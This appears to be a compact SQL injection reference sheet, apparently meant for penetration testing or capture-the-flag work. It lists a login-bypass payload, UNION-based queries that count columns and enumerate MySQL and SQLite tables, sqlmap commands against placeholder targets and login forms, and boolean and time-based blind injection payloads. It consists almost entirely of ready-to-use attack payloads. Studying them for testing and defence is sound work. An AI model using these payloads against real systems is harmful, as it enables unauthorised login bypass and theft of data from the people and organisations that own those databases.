# SQL Injection Reference
Tags: SQL injection, SQLi, UNION, login bypass, sqlmap, MySQL, SQLite, blind SQL

## Manual Testing
- Add `'` to any input — watch for SQL errors
- Login bypass: `username=admin'-- &password=anything`

## UNION-Based
- Count columns: `' ORDER BY 1--` incrementing until error, then `UNION SELECT null,null...`
- MySQL extract: `UNION SELECT 1,group_concat(table_name),3 FROM information_schema.tables WHERE table_schema=database()--`
- SQLite: `UNION SELECT 1,group_concat(name),3 FROM sqlite_master WHERE type='table'--`

## sqlmap
- Basic: `sqlmap -u "http://<target>/page?id=1" --dbs --batch`
- Login form: `sqlmap -u "http://<target>/login" --data "user=x&pass=y" --dbs`

## Blind SQLi
- Boolean: `' AND 1=1--` vs `' AND 1=2--` (different page = injectable)
- Time MySQL: `' AND SLEEP(5)--`; Time PG: `'; SELECT pg_sleep(5)--`
- sqlmap time-based: `sqlmap -u "..." --technique=T --level=3`
